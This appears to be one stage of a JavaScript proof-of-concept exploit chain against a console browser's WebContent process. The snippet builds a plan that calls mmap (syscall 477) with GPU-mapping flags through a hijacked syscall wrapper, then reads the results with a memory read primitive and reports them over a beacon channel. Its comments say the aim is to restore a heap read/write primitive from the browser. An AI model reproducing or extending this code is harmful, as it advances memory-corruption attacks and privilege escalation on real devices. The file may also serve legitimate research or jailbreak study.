function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

// Frame 7: the GPU mmap (477) from WebContent. In the game era this was the
// heap R/W primitive (mapping GPU-adjacent memory userland-accessible). If it
// answers from the browser process, the Lua-era primitive returns to a
// licence-immortal lane. Two calls only; the mapping address in the return
// slot decides the next frame.
function poc_run() {
  const plan = [];
  plan.push(poc_syscall(0x1dd, [0, 0x200000, 0x33, 0x1002, 0xffffffff, 0]));
  plan.push(poc_call(native_context.targets.errno_fn, []));

  setTimeout(() => {
    try {
      const slot = (k) => BigInt(stage_view.getUint32(RESULT_OFF + k * 8 + 4, true)) * 4294967296n +
        BigInt(stage_view.getUint32(RESULT_OFF + k * 8, true));
      const mmap_ret = slot(1);
      const errno_ptr = Number(slot(2));
      const en = read32(errno_ptr);
      beacon('GPU', 'mmap=0x' + mmap_ret.toString(16) + '|errno=' + en);
      flush_beacons();
    } catch (e) {
      beacon('ERR_ERR', String(e));
      flush_beacons();
    }
  }, 2000);

  return plan;
}
